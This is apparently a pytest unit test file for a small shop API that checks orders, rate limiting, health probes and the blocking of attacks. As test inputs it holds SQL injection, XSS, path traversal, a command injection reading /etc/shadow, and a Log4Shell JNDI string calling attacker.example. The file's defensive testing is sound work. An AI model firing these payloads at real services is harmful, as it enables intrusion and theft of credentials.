"""Unit tests for the store service: business logic, attack detection, probes and chaos guards."""
import importlib
import sys
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "app"))


@pytest.fixture
def client(tmp_path, monkeypatch):
    monkeypatch.setenv("DATA_DIR", str(tmp_path))
    monkeypatch.setenv("ADMIN_TOKEN", "admin-secret")
    monkeypatch.setenv("CHAOS_ENABLED", "false")
    from prometheus_client import REGISTRY
    for collector, names in list(REGISTRY._collector_to_names.items()):   # fresh metrics for each test
        if any(n.startswith("shop_") for n in names):
            REGISTRY.unregister(collector)
    if "main" in sys.modules:
        main = importlib.reload(sys.modules["main"])
    else:
        import main
    return TestClient(main.app)


def test_catalogue_and_order(client):
    assert len(client.get("/products").json()) == 6
    r = client.post("/orders", json={"product_id": 1, "quantity": 2})
    assert r.status_code == 201 and r.json()["total"] == 1598.0
    assert client.get("/products/1").json()["stock"] == 498


def test_order_validation(client):
    assert client.post("/orders", json={"product_id": 1, "quantity": 50}).status_code == 422
    assert client.post("/orders", json={"product_id": 999, "quantity": 1}).status_code == 404


@pytest.mark.parametrize("path, ua, body", [
    ("/products?q=' OR 1=1 --", "Mozilla/5.0", None),
    ("/products?q=<script>alert(1)</script>", "Mozilla/5.0", None),
    ("/products?q=../../etc/passwd", "Mozilla/5.0", None),
    ("/products", "sqlmap/1.8", None),
    ("/orders", "Mozilla/5.0", '{"product_id": 1, "quantity": 1, "note": "1; cat /etc/shadow"}'),
])
def test_attacks_are_blocked_and_counted(client, path, ua, body):
    if body:
        r = client.post(path, content=body, headers={"user-agent": ua, "content-type": "application/json"})
    else:
        r = client.get(path, headers={"user-agent": ua})
    assert r.status_code == 403 and r.json()["blocked_by"] == "app"
    assert "shop_attacks_blocked_total{" in client.get("/metrics").text


def test_log4shell_in_any_header_is_blocked(client):
    r = client.get("/products", headers={"x-api-version": "${jndi:ldap://attacker.example/a}"})
    assert r.status_code == 403 and r.json()["reason"] == "log4shell"


def test_normal_searches_are_not_blocked(client):
    for q in ["usb-c hub", "phone's charger", "keyboard & mouse", "smart watch 2024"]:
        assert client.get("/products", params={"q": q}).status_code == 200


def test_rate_limit_is_shared_across_replicas():
    """Two replicas sharing one Redis must enforce one combined limit."""
    import fakeredis
    from security import LoginRateLimiter
    shared = fakeredis.FakeRedis()
    pod_a, pod_b = LoginRateLimiter(redis_client=shared), LoginRateLimiter(redis_client=shared)
    results = [(pod_a if i % 2 else pod_b).allow("ip:203.0.113.7") for i in range(8)]
    assert results == [True] * 5 + [False] * 3


def test_rate_limit_falls_back_when_redis_is_down():
    from security import LoginRateLimiter

    class Down:
        def incr(self, *_):
            raise ConnectionError("redis unavailable")
    lim = LoginRateLimiter(redis_client=Down())
    assert [lim.allow("k") for _ in range(6)] == [True] * 5 + [False]
    assert lim.backend_errors == 6


def test_spoofed_forwarded_for_is_ignored(client):
    codes = [client.post("/login", json={"email": "victim@example.com", "password": "x"},
                         headers={"x-forwarded-for": f"10.0.0.{i}, 198.51.100.9"}).status_code for i in range(7)]
    assert codes[5:] == [429, 429]          # rotating the fake first address does not reset the limit


def test_login_is_rate_limited(client):
    codes = [client.post("/login", json={"email": "a@b.co", "password": "x"}).status_code for _ in range(7)]
    assert codes[:5] == [401] * 5 and codes[5:] == [429, 429]


def test_chaos_endpoints_are_hidden_unless_enabled(client):
    assert client.post("/chaos/crash", headers={"x-chaos-token": "anything"}).status_code == 404


def test_cleanup_needs_token_and_frees_space(client, tmp_path):
    (tmp_path / "tmp" / "junk.bin").write_bytes(b"x" * 4096)
    assert client.post("/admin/cleanup").status_code == 403
    assert client.post("/admin/cleanup", headers={"x-admin-token": "admin-secret"}).json()["freed_bytes"] == 4096


def test_readiness_fails_when_volume_nearly_full(client, tmp_path, monkeypatch):
    import main
    monkeypatch.setattr(main, "DISK_CAPACITY", 1000)
    (tmp_path / "tmp" / "big.bin").write_bytes(b"x" * 990)
    assert client.get("/health/ready").status_code == 503
    assert client.get("/health/live").status_code == 200
